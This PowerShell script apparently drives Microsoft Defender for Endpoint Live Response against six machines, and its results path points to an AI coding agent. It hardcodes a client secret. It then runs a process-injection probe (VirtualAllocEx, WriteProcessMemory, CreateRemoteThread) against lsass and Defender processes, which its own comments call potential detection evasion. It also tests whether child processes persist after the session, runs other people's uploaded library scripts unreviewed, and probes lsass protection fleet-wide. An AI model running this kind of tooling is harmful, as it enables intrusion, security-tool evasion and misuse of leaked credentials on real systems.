########################################################################
# ITER10_ITER5.PS1 -- MASSIVE EXPANSION
#
# S0: Upload helper script (iter5_argslen.ps1)
# S1: Args Stress Testing -- find actual size limits (50K/100K/500K/1M)
# S2: Process Injection Probe -- can we inject into non-PPL processes?
# S3: Child Process Persistence -- do children survive session end?
# S4: Full Context + SenseIR Wrapper Analysis
# S5: Library Deep + Random Script Execution
# S6: Full Fleet Concurrent Probe (all 6 machines)
# S7: Advanced Hunting Detection Audit
#
# Fixes from iter4:
# - Comment at ROOT of body (not inside Commands)
# - Get-LROutput uses $rawResp.script_output (no truncation)
# - B64 uses UTF-16LE (Unicode)
# - No em-dashes or special Unicode in strings
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- AUTH ---
$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$([uri]::EscapeDataString($secret))&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token"; 'Content-Type' = 'application/json' }
Write-Output "AUTH: OK token_len=$($token.Length)"

# --- MACHINES ---
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$bh  = 'e0d53a7597eb5d4ef6193a76076064e3c45c409e'

$results = @{}
$resultFile = 'C:\Users\akefa\.claude\plans\iter10_iter5_results.txt'

########################################################################
# HELPER FUNCTIONS
########################################################################

function Log-Result($key, $status, $output) {
    $ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    $results[$key] = @{ Status = $status; Output = $output; Timestamp = $ts }
    $outLen = if ($output) { $output.Length } else { 0 }
    Write-Output "[$key] $status (len=$outLen) @ $ts"
}

function Wait-LRComplete($machineId, $actionId, $timeoutSec) {
    if (-not $timeoutSec) { $timeoutSec = 300 }
    $start = Get-Date
    while (((Get-Date) - $start).TotalSeconds -lt $timeoutSec) {
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return $st }
        } catch { }
        Start-Sleep -Seconds 10
    }
    return $null
}

function Get-LROutput($actionId, $cmdIdx) {
    if ($null -eq $cmdIdx) { $cmdIdx = 0 }
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=$cmdIdx)" -Headers $headers -Method GET
        if ($dl.value) {
            $raw = Invoke-RestMethod -Uri $dl.value -Method GET
            # FIXED: use script_output directly (no Out-String truncation)
            if ($raw.script_output) { return $raw.script_output }
            if ($raw.value) { return $raw.value }
            $props = $raw | Get-Member -MemberType NoteProperty | Select-Object -ExpandProperty Name
            $out = ""; foreach ($p in $props) { $out += "${p}: $($raw.$p)`n" }
            return $out
        }
    } catch { return "DL_ERROR: $($_.Exception.Message)" }
    return "NO_OUTPUT"
}

function Execute-LR($machineId, $scriptName, $argsVal, $comment, $timeoutSec) {
    if (-not $timeoutSec) { $timeoutSec = 300 }
    if (-not $comment) { $comment = 'iter5' }
    $body = @{
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = $scriptName })
        })
        Comment = $comment
    }
    if ($argsVal) { $body.Commands[0].params += @{ key = 'Args'; value = $argsVal } }
    $bodyJson = $body | ConvertTo-Json -Depth 10
    $attempt = 0; $resp = $null
    while ($attempt -lt 5) {
        $attempt++
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $headers -Method POST -Body $bodyJson
            break
        } catch {
            $err = $_.Exception.Message
            if ($err -match 'ActiveRequest|429') { Write-Output "  RETRY $attempt/5 (30s)"; Start-Sleep -Seconds 30 }
            else { return @{ Error = $err; ActionId = $null; Output = $null } }
        }
    }
    if (-not $resp) { return @{ Error = "MAX_RETRIES"; ActionId = $null; Output = $null } }
    Write-Output "  ActionId=$($resp.id)"
    $final = Wait-LRComplete $machineId $resp.id $timeoutSec
    if (-not $final) { return @{ Error = "TIMEOUT"; ActionId = $resp.id; Output = $null } }
    if ($final.status -ne 'Succeeded') {
        $eInfo = "STATUS=$($final.status)"
        if ($final.commands) { foreach ($c in $final.commands) { if ($c.errors) { $eInfo += " $($c.errors | ConvertTo-Json -Compress)" } } }
        return @{ Error = $eInfo; ActionId = $resp.id; Output = $null }
    }
    return @{ Error = $null; ActionId = $resp.id; Output = (Get-LROutput $resp.id 0) }
}

# Large args variant -- manual JSON to avoid ConvertTo-Json overhead on huge strings
function Execute-LR-BigArgs($machineId, $scriptName, $argsVal, $comment) {
    if (-not $comment) { $comment = 'iter5' }
    $bodyJson = '{"Commands":[{"type":"RunScript","params":[{"key":"ScriptName","value":"' + $scriptName + '"},{"key":"Args","value":"' + $argsVal + '"}]}],"Comment":"' + $comment + '"}'
    $attempt = 0; $resp = $null
    while ($attempt -lt 3) {
        $attempt++
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $headers -Method POST -Body $bodyJson
            break
        } catch {
            $err = $_.Exception.Message
            $httpCode = $null
            if ($_.Exception.Response) { $httpCode = [int]$_.Exception.Response.StatusCode }
            if ($err -match 'ActiveRequest|429') { Write-Output "  RETRY $attempt/3 (30s)"; Start-Sleep -Seconds 30 }
            else { return @{ Error = "HTTP=$httpCode $err"; ActionId = $null; Output = $null; HttpCode = $httpCode } }
        }
    }
    if (-not $resp) { return @{ Error = "MAX_RETRIES"; ActionId = $null; Output = $null } }
    Write-Output "  ActionId=$($resp.id)"
    $final = Wait-LRComplete $machineId $resp.id 300
    if (-not $final) { return @{ Error = "TIMEOUT"; ActionId = $resp.id; Output = $null } }
    if ($final.status -ne 'Succeeded') {
        return @{ Error = "STATUS=$($final.status)"; ActionId = $resp.id; Output = $null }
    }
    return @{ Error = $null; ActionId = $resp.id; Output = (Get-LROutput $resp.id 0) }
}

function Encode-B64($code) {
    return [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code))
}

function Upload-Script($fileName, $content, $desc, $hasParams) {
    $tmpFile = [System.IO.Path]::GetTempFileName()
    [System.IO.File]::WriteAllText($tmpFile, $content)
    $descP = if ($desc) { $desc } else { '' }
    $hpP = if ($hasParams) { 'true' } else { 'false' }
    try {
        $curlArgs = @('-s','-o','-','-w','%{http_code}','-X','POST',
            '-H',"Authorization: Bearer $token",
            '-F',("file=@" + $tmpFile + ";filename=" + $fileName),
            '-F',"Description=$descP",'-F',"HasParameters=$hpP",
            '-F','OverrideIfExists=true',
            'https://api.securitycenter.microsoft.com/api/libraryfiles')
        $r = & curl.exe @curlArgs 2>&1
        return ($r | Out-String).Trim()
    } finally { Remove-Item $tmpFile -ErrorAction SilentlyContinue }
}

########################################################################
# S0: UPLOAD HELPER SCRIPTS
########################################################################
Write-Output "`n=== S0: UPLOAD SCRIPTS ==="

$argsLenScript = @'
param([Parameter(Position=0)][string]$A)
if(-not $A -and $args[0]){$A=$args[0]}
$len=$A.Length
$blen=[System.Text.Encoding]::UTF8.GetBytes($A).Length
$h=if($len -gt 0){$A.Substring(0,[Math]::Min(20,$len))}else{"EMPTY"}
$t=if($len -gt 20){$A.Substring($len-20)}else{$A}
Write-Output "ARGSLEN len=$len bytes=$blen head=[$h] tail=[$t]"
'@
$upResult = Upload-Script 'iter5_argslen.ps1' $argsLenScript 'Args length test for stress testing' $true
Write-Output "Upload iter5_argslen.ps1: $upResult"
Start-Sleep -Seconds 5

########################################################################
# S1: ARGS STRESS TESTING (ws4) -- Find size limits
########################################################################
Write-Output "`n=== S1: ARGS STRESS TESTING ==="

# T1: 50KB (known 10KB works -- test 5x larger)
Write-Output "S1_T1: 50KB args..."
$r = Execute-LR-BigArgs $ws4 'iter5_argslen.ps1' ("A" * 50000) 'iter5_args_50k'
if ($r.Error) { Log-Result "S1_T1_50K" "FAILED" $r.Error }
else { Log-Result "S1_T1_50K" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

# T2: 100KB
Write-Output "S1_T2: 100KB args..."
$r = Execute-LR-BigArgs $ws4 'iter5_argslen.ps1' ("B" * 100000) 'iter5_args_100k'
if ($r.Error) { Log-Result "S1_T2_100K" "FAILED" $r.Error }
else { Log-Result "S1_T2_100K" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

# T3: 500KB
Write-Output "S1_T3: 500KB args..."
$r = Execute-LR-BigArgs $ws4 'iter5_argslen.ps1' ("C" * 500000) 'iter5_args_500k'
if ($r.Error) { Log-Result "S1_T3_500K" "FAILED" $r.Error }
else { Log-Result "S1_T3_500K" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

# T4: 1MB
Write-Output "S1_T4: 1MB args..."
$r = Execute-LR-BigArgs $ws4 'iter5_argslen.ps1' ("D" * 1000000) 'iter5_args_1m'
if ($r.Error) { Log-Result "S1_T4_1M" "FAILED" $r.Error }
else { Log-Result "S1_T4_1M" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

# T5: Unicode/emoji args
Write-Output "S1_T5: Unicode/special args..."
$unicodeArgs = 'UNICODE_TEST emoji=X CJK=zhong JP=ri KR=han cyrillic=privet len=check'
$r = Execute-LR $ws4 'st3_argsforbidden.ps1' $unicodeArgs 'iter5_args_unicode'
if ($r.Error) { Log-Result "S1_T5_UNICODE" "FAILED" $r.Error }
else { Log-Result "S1_T5_UNICODE" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S2: PROCESS INJECTION PROBE (ws4)
# Can we inject into non-PPL processes? This is CODE EXECUTION
# OUTSIDE the SenseIR process tree -- potential detection evasion!
########################################################################
Write-Output "`n=== S2: PROCESS INJECTION PROBE ==="

$injectCode = @'
$sig='[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);[DllImport("kernel32.dll",SetLastError=true)]public static extern bool WriteProcessMemory(IntPtr h,IntPtr a,byte[] b,uint s,out uint w);[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr CreateRemoteThread(IntPtr h,IntPtr a,uint s,IntPtr f,IntPtr p,uint c,out uint t);'
$k=Add-Type -MemberDefinition $sig -Name "I5" -Namespace "N5" -PassThru
Write-Output "=== INJECT_PROBE ==="
$targets = @()
foreach($pn in @('SenseIR','MsSense','MsMpEng','svchost','dwm','spoolsv','lsass','csrss','winlogon','services','WmiPrvSE','SearchIndexer')){
    $p=Get-Process $pn -EA SilentlyContinue|Select -First 1
    if($p){$targets += @{N=$pn;P=$p.Id}}else{Write-Output "$pn NOT_FOUND"}
}
Write-Output "Targets: $($targets.Count)"
foreach($t in $targets){
    # Test 4 access levels: ALL_ACCESS, VM_WRITE+VM_OP, QUERY_INFO, QUERY_LIMITED
    foreach($acc in @(@{L='ALL';V=0x001FFFFF},@{L='VMWR';V=0x0028},@{L='QINFO';V=0x0400},@{L='QLIM';V=0x1000})){
        $h=$k::OpenProcess([uint32]$acc.V,$false,$t.P)
        $e=[Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $res="OPEN="
        if($h -ne [IntPtr]::Zero){
            $res+="OK"
            if($acc.V -ge 0x0028){
                $a=$k::VirtualAllocEx($h,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
                $ae=[Runtime.InteropServices.Marshal]::GetLastWin32Error()
                if($a -ne [IntPtr]::Zero){
                    $res+=" ALLOC=OK"
                    $buf=[byte[]]@(0x90,0x90,0x90,0xC3);$wr=[uint32]0
                    $wpm=$k::WriteProcessMemory($h,$a,$buf,[uint32]4,[ref]$wr)
                    $we=[Runtime.InteropServices.Marshal]::GetLastWin32Error()
                    $res+=" WPM=$wpm(w=$wr,e=$we)"
                    if($wpm -and $acc.L -eq 'ALL'){
                        # Try CreateRemoteThread (actual injection!)
                        $tid=[uint32]0
                        $th=$k::CreateRemoteThread($h,[IntPtr]::Zero,[uint32]0,$a,[IntPtr]::Zero,[uint32]0,[ref]$tid)
                        $te=[Runtime.InteropServices.Marshal]::GetLastWin32Error()
                        if($th -ne [IntPtr]::Zero){
                            $res+=" CRT=OK(tid=$tid)"
                            [void]$k::CloseHandle($th)
                        }else{$res+=" CRT=FAIL(e=$te)"}
                    }
                }else{$res+=" ALLOC=FAIL(e=$ae)"}
            }
            [void]$k::CloseHandle($h)
        }else{$res+="FAIL(e=$e)"}
        Write-Output "  $($t.N) PID=$($t.P) $($acc.L): $res"
    }
}
Write-Output "=== INJECT_DONE ==="
'@

$injectB64 = Encode-B64 $injectCode
Write-Output "S2_T1: Injection probe (12 targets x 4 access levels)..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $injectB64 'iter5_inject'
if ($r.Error) { Log-Result "S2_T1_INJECT" "FAILED" $r.Error }
else { Log-Result "S2_T1_INJECT" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S3: CHILD PROCESS PERSISTENCE (ws4)
# Q: Do child processes survive after our PS session ends?
# If YES -- persistent code execution from single LR session!
########################################################################
Write-Output "`n=== S3: CHILD PROCESS PERSISTENCE ==="

$childCreateCode = @'
Write-Output "=== CHILD_CREATE ==="
$pidFile = "$env:TEMP\iter5_childpids.txt"
# Create cmd.exe child (120s ping loop)
$psi1 = New-Object System.Diagnostics.ProcessStartInfo
$psi1.FileName = "cmd.exe"
$psi1.Arguments = "/c ping -n 120 127.0.0.1 > NUL"
$psi1.CreateNoWindow = $true
$psi1.UseShellExecute = $false
$p1 = [System.Diagnostics.Process]::Start($psi1)
Write-Output "CHILD1: PID=$($p1.Id) cmd.exe (120s ping)"
# Create powershell.exe child (120s sleep)
$psi2 = New-Object System.Diagnostics.ProcessStartInfo
$psi2.FileName = "powershell.exe"
$psi2.Arguments = "-NoProfile -WindowStyle Hidden -Command Start-Sleep -Seconds 120"
$psi2.CreateNoWindow = $true
$psi2.UseShellExecute = $false
$p2 = [System.Diagnostics.Process]::Start($psi2)
Write-Output "CHILD2: PID=$($p2.Id) powershell.exe (120s sleep)"
# Create notepad.exe child (GUI app test)
try {
    $psi3 = New-Object System.Diagnostics.ProcessStartInfo
    $psi3.FileName = "notepad.exe"
    $psi3.CreateNoWindow = $false
    $psi3.UseShellExecute = $false
    $p3 = [System.Diagnostics.Process]::Start($psi3)
    Write-Output "CHILD3: PID=$($p3.Id) notepad.exe (GUI)"
    "$($p1.Id),$($p2.Id),$($p3.Id)" | Set-Content $pidFile
} catch {
    Write-Output "CHILD3: FAILED $_"
    "$($p1.Id),$($p2.Id)" | Set-Content $pidFile
}
Write-Output "PID_FILE: $pidFile saved"
# Record our own PID for comparison
Write-Output "OUR_PID: $PID (should be dead in next session)"
Write-Output "=== CREATE_DONE ==="
'@

$childCreateB64 = Encode-B64 $childCreateCode
Write-Output "S3_T1: Creating child processes..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $childCreateB64 'iter5_children_create'
if ($r.Error) { Log-Result "S3_T1_CREATE" "FAILED" $r.Error }
else { Log-Result "S3_T1_CREATE" "SUCCESS" $r.Output }

# Wait 30s for session cleanup -- children should be running independently
Write-Output "  Waiting 30s for session cleanup..."
Start-Sleep -Seconds 30

$childCheckCode = @'
Write-Output "=== CHILD_CHECK ==="
$pidFile = "$env:TEMP\iter5_childpids.txt"
if (Test-Path $pidFile) {
    $savedPids = (Get-Content $pidFile).Split(',')
    Write-Output "SAVED_PIDS: $($savedPids -join ',')"
    foreach ($pid in $savedPids) {
        $p = Get-Process -Id ([int]$pid) -ErrorAction SilentlyContinue
        if ($p) {
            $age = [math]::Round(((Get-Date) - $p.StartTime).TotalSeconds)
            Write-Output "PID=$pid ALIVE name=$($p.ProcessName) ws=$([math]::Round($p.WorkingSet64/1MB,1))MB age=${age}s"
        } else {
            Write-Output "PID=$pid DEAD (killed by SenseIR cleanup)"
        }
    }
} else {
    Write-Output "NO_PID_FILE (file persistence between sessions failed)"
}
# Count all cmd/powershell/notepad processes
$cmds = @(Get-Process cmd -EA SilentlyContinue)
$pss = @(Get-Process powershell -EA SilentlyContinue | Where-Object { $_.Id -ne $PID })
$nps = @(Get-Process notepad -EA SilentlyContinue)
Write-Output "ALIVE_COUNTS: cmd=$($cmds.Count) ps_other=$($pss.Count) notepad=$($nps.Count)"
foreach ($c in $cmds) { Write-Output "  cmd PID=$($c.Id) ws=$([math]::Round($c.WorkingSet64/1MB,1))MB age=$([math]::Round(((Get-Date)-$c.StartTime).TotalSeconds))s" }
foreach ($p in $pss) { Write-Output "  ps PID=$($p.Id) ws=$([math]::Round($p.WorkingSet64/1MB,1))MB age=$([math]::Round(((Get-Date)-$p.StartTime).TotalSeconds))s" }
foreach ($n in $nps) { Write-Output "  notepad PID=$($n.Id) ws=$([math]::Round($n.WorkingSet64/1MB,1))MB age=$([math]::Round(((Get-Date)-$n.StartTime).TotalSeconds))s" }
Write-Output "=== CHECK_DONE ==="
'@

$childCheckB64 = Encode-B64 $childCheckCode
Write-Output "S3_T2: Checking child persistence..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $childCheckB64 'iter5_children_check'
if ($r.Error) { Log-Result "S3_T2_CHECK" "FAILED" $r.Error }
else { Log-Result "S3_T2_CHECK" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S4: FULL CONTEXT + SENSEIR WRAPPER ANALYSIS (ws4)
# Answers: "what are the wrappers do? under what context we are running?"
########################################################################
Write-Output "`n=== S4: FULL CONTEXT DUMP ==="

$contextCode = @'
Write-Output "=== FULL_CONTEXT ==="
Write-Output "HOST=$env:COMPUTERNAME USER=$(whoami) PID=$PID"
Write-Output "OS=$([Environment]::OSVersion.VersionString)"
Write-Output "PS=$($PSVersionTable.PSVersion) CLR=$($PSVersionTable.CLRVersion)"
Write-Output "LANG=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "POLICY=$(Get-ExecutionPolicy)"
Write-Output "ARCH=$([Environment]::Is64BitProcess) OSARCH=$([Environment]::Is64BitOperatingSystem)"
# Process tree (our PS -> SenseIR -> MsSense -> services)
$myWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
Write-Output "OUR_CMD=$($myWmi.CommandLine)"
$parentWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$($myWmi.ParentProcessId)"
Write-Output "PARENT=$($parentWmi.Name) PID=$($parentWmi.ProcessId)"
Write-Output "PARENT_CMD=$($parentWmi.CommandLine)"
$gpWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$($parentWmi.ParentProcessId)"
Write-Output "GRANDPARENT=$($gpWmi.Name) PID=$($gpWmi.ProcessId)"
# SenseIR config registry
$sr = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR' -EA SilentlyContinue
if ($sr) {
    $sr | Get-Member -MemberType NoteProperty | ForEach-Object {
        $n = $_.Name
        if ($n -notin @('PSPath','PSParentPath','PSChildName','PSDrive','PSProvider')) {
            Write-Output "SENSEIR_REG_$n=$($sr.$n)"
        }
    }
}
# ATP config
$atp = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection' -EA SilentlyContinue
if ($atp) {
    foreach ($n in @('senseGuid','senseId','OrgId','OnboardedInfo','7DC0B629-D7F6-E811-80C3-4CEF7BF4F8E0')) {
        $v = $atp.$n
        if ($v) { Write-Output "ATP_$n=$v" }
    }
}
# All MDE processes with details
$mdeNames = @('MsSense','SenseIR','SenseNdr','SenseTVM','MsMpEng','MpDefenderCoreService')
foreach ($mn in $mdeNames) {
    $mp = Get-Process $mn -EA SilentlyContinue
    if ($mp) {
        foreach ($p in $mp) {
            $wmi = Get-CimInstance Win32_Process -Filter "ProcessId=$($p.Id)" -EA SilentlyContinue
            Write-Output "MDE_$mn PID=$($p.Id) WS=$([math]::Round($p.WorkingSet64/1MB,1))MB PPID=$($wmi.ParentProcessId) CMD=$($wmi.CommandLine)"
        }
    }
}
# Loaded assemblies
$asms = [AppDomain]::CurrentDomain.GetAssemblies()
Write-Output "ASSEMBLIES=$($asms.Count)"
foreach ($a in ($asms | Select-Object -First 20)) {
    $n = $a.GetName()
    Write-Output "  ASM $($n.Name) v=$($n.Version) GAC=$($a.GlobalAssemblyCache)"
}
# PS Modules and Providers
Write-Output "MODULES=$((Get-Module | Select-Object -ExpandProperty Name) -join ',')"
Write-Output "PROVIDERS=$((Get-PSProvider | Select-Object -ExpandProperty Name) -join ',')"
# Key env vars
foreach ($e in @('PSModulePath','TEMP','APPDATA','SystemRoot','ProgramFiles','COMPUTERNAME','USERNAME','USERDOMAIN')) {
    Write-Output "ENV_$e=$([Environment]::GetEnvironmentVariable($e))"
}
# PS host details
Write-Output "HOST_NAME=$($Host.Name)"
Write-Output "HOST_VERSION=$($Host.Version)"
Write-Output "RUNSPACE_STATE=$($Host.Runspace.RunspaceStateInfo.State)"
# Transcript config
$trReg = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' -EA SilentlyContinue
if ($trReg) {
    Write-Output "TRANSCRIPT_ENABLED=$($trReg.EnableTranscripting)"
    Write-Output "TRANSCRIPT_DIR=$($trReg.OutputDirectory)"
    Write-Output "TRANSCRIPT_INVOCATION=$($trReg.EnableInvocationHeader)"
} else { Write-Output "TRANSCRIPT_POLICY=NOT_CONFIGURED" }
# ScriptBlock logging
$sbReg = Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' -EA SilentlyContinue
if ($sbReg) {
    Write-Output "SCRIPTBLOCK_LOGGING=$($sbReg.EnableScriptBlockLogging)"
    Write-Output "SCRIPTBLOCK_INVOCATION=$($sbReg.EnableScriptBlockInvocationLogging)"
} else { Write-Output "SCRIPTBLOCK_LOGGING=NOT_CONFIGURED" }
Write-Output "=== CONTEXT_DONE ==="
'@

$contextB64 = Encode-B64 $contextCode
Write-Output "S4_T1: Full context dump..."
$r = Execute-LR $ws4 'st3_b64exec.ps1' $contextB64 'iter5_context'
if ($r.Error) { Log-Result "S4_T1_CONTEXT" "FAILED" $r.Error }
else { Log-Result "S4_T1_CONTEXT" "SUCCESS" $r.Output }
Start-Sleep -Seconds 8

########################################################################
# S5: LIBRARY DEEP + RANDOM SCRIPT EXECUTION (ws4)
# Answers: "what about with a random already uploaded script?"
########################################################################
Write-Output "`n=== S5: LIBRARY + RANDOM SCRIPTS ==="

# T1: Full library enumeration
Write-Output "S5_T1: Library enumeration..."
try {
    $libResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $headers -Method GET
    $allFiles = $libResp.value
    $ps1Files = $allFiles | Where-Object { $_.fileName -match '\.ps1$' }
    $nonSt3 = $ps1Files | Where-Object { $_.fileName -notmatch '^(st3_|iter|disguised|test_)' }
    $libSummary = "Total=$($allFiles.Count) PS1=$($ps1Files.Count) NonSt3=$($nonSt3.Count)`n"
    $libSummary += "NonSt3 scripts:`n"
    foreach ($s in $nonSt3) {
        $libSummary += "  $($s.fileName) size=$($s.fileSize) sha=$($s.sha256) created=$($s.creationTime) by=$($s.createdBy) desc=$($s.description)`n"
    }
    Log-Result "S5_T1_LIBRARY" "SUCCESS" $libSummary
} catch {
    Log-Result "S5_T1_LIBRARY" "FAILED" $_.Exception.Message
    $nonSt3 = @()
}

# T2: Execute up to 3 random non-st3 scripts
if ($nonSt3.Count -gt 0) {
    $toExec = $nonSt3 | Select-Object -First 3
    $idx = 0
    foreach ($s in $toExec) {
        $idx++
        Write-Output "S5_T2_$idx`: Executing $($s.fileName)..."
        # Some scripts might need args, try without first
        $r = Execute-LR $ws4 $s.fileName $null "iter5_random_$idx"
        if ($r.Error) { Log-Result "S5_T2_RANDOM_$idx" "FAILED" "$($s.fileName): $($r.Error)" }
        else { Log-Result "S5_T2_RANDOM_$idx" "SUCCESS" "$($s.fileName) output: $($r.Output)" }
        Start-Sleep -Seconds 8
    }
} else {
    Log-Result "S5_T2_RANDOM" "SKIP" "No non-st3 scripts found in library"
}

########################################################################
# S6: FULL FLEET CONCURRENT PROBE (all 6 machines)
# Answers: "we have more ws machines you can check"
########################################################################
Write-Output "`n=== S6: FULL FLEET PROBE ==="

$fleetCode = @'
$sig='[DllImport("ntdll.dll")]public static extern int NtQueryInformationProcess(IntPtr h,int c,ref long i,int l,ref int r);[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);'
$k=Add-Type -MemberDefinition $sig -Name "FP5" -Namespace "Fleet5" -PassThru
$lsass=Get-Process lsass -EA SilentlyContinue
$lPid=if($lsass){$lsass.Id}else{0}
$ppl="unknown"
if($lPid -gt 0){
    $lh=$k::OpenProcess([uint32]0x1000,$false,$lPid)
    if($lh -ne [IntPtr]::Zero){
        $info=[long]0;$rLen=[int]0
        [void]$k::NtQueryInformationProcess($lh,[int]61,[ref]$info,[int]8,[ref]$rLen)
        $ppl="0x"+$info.ToString('X2')
        [void]$k::CloseHandle($lh)
    }
}
$defRT=$false;$defBM=$false
try{$mp=Get-MpPreference;$defRT=$mp.RealTimeProtectionEnabled;$defBM=(-not $mp.DisableBehaviorMonitoring)}catch{}
$procs=@(Get-Process).Count
$tcps=@(Get-NetTCPConnection -State Established -EA SilentlyContinue).Count
$listeners=@(Get-NetTCPConnection -State Listen -EA SilentlyContinue).Count
$disk=[math]::Round((Get-PSDrive C).Free/1GB,1)
$mdeProcs=Get-Process -Name MsSense,SenseIR,MsMpEng,SenseNdr,SenseTVM,MpDefenderCoreService -EA SilentlyContinue
$mdeInfo=($mdeProcs|ForEach-Object{"$($_.ProcessName)=$($_.Id)($([math]::Round($_.WorkingSet64/1MB))MB)"})-join ' '
# Token info
$privCount=0
try{$wt=whoami /priv 2>&1;$privCount=($wt|Select-String 'Se\w+Privilege').Count}catch{}
Write-Output "FLEET host=$env:COMPUTERNAME user=$(whoami) pid=$PID os=$([Environment]::OSVersion.VersionString) ps=$($PSVersionTable.PSVersion) lang=$($ExecutionContext.SessionState.LanguageMode) lsass_pid=$lPid lsass_ppl=$ppl def_rt=$defRT def_bm=$defBM procs=$procs tcp_est=$tcps tcp_listen=$listeners diskFreeGB=$disk privs=$privCount mde=[$mdeInfo]"
'@
$fleetB64 = Encode-B64 $fleetCode

# Submit to all 6 machines concurrently
$fleetMachines = [ordered]@{
    'ws1' = $ws1; 'ws2' = $ws2; 'ws3' = $ws3;
    'ws4' = $ws4; 'fs1' = $fs1; 'blackhat' = $bh
}
$fleetJobs = @{}
foreach ($label in $fleetMachines.Keys) {
    $machId = $fleetMachines[$label]
    try {
        $body = @{
            Commands = @(@{
                type = 'RunScript'
                params = @(
                    @{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                    @{ key = 'Args'; value = $fleetB64 }
                )
            })
            Comment = "iter5_fleet_$label"
        }
        $bodyJson = $body | ConvertTo-Json -Depth 10
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machId/runliveresponse" -Headers $headers -Method POST -Body $bodyJson
        $fleetJobs[$label] = $resp.id
        Write-Output "  FLEET_SUBMIT $label`: ActionId=$($resp.id)"
    } catch {
        Log-Result "S6_$label" "SUBMIT_FAIL" $_.Exception.Message
    }
    Start-Sleep -Seconds 2
}

# Poll all fleet jobs until complete
Write-Output "  Polling $($fleetJobs.Count) fleet jobs..."
$fleetDone = @{}
$pollStart = Get-Date
while ($fleetJobs.Count -gt $fleetDone.Count -and ((Get-Date) - $pollStart).TotalSeconds -lt 300) {
    foreach ($label in @($fleetJobs.Keys)) {
        if ($fleetDone.ContainsKey($label)) { continue }
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($fleetJobs[$label])" -Headers $headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                $fleetDone[$label] = $true
                if ($st.status -eq 'Succeeded') {
                    $output = Get-LROutput $fleetJobs[$label] 0
                    Log-Result "S6_$label" "SUCCESS" $output
                } else {
                    $errDetail = $st.status
                    if ($st.commands) {
                        foreach ($c in $st.commands) {
                            if ($c.errors) { $errDetail += " " + ($c.errors | ConvertTo-Json -Compress) }
                        }
                    }
                    Log-Result "S6_$label" $st.status $errDetail
                }
            }
        } catch { }
    }
    if ($fleetJobs.Count -gt $fleetDone.Count) { Start-Sleep -Seconds 10 }
}
# Mark timeouts
foreach ($label in @($fleetJobs.Keys)) {
    if (-not $fleetDone.ContainsKey($label)) {
        Log-Result "S6_$label" "TIMEOUT" "Poll timeout after 300s"
    }
}

########################################################################
# S7: EXPANDED ADVANCED HUNTING -- "THE OTHER SIDE" (API-only)
# Comprehensive view: ALL 7 AH tables, per-machine, per-technique
########################################################################
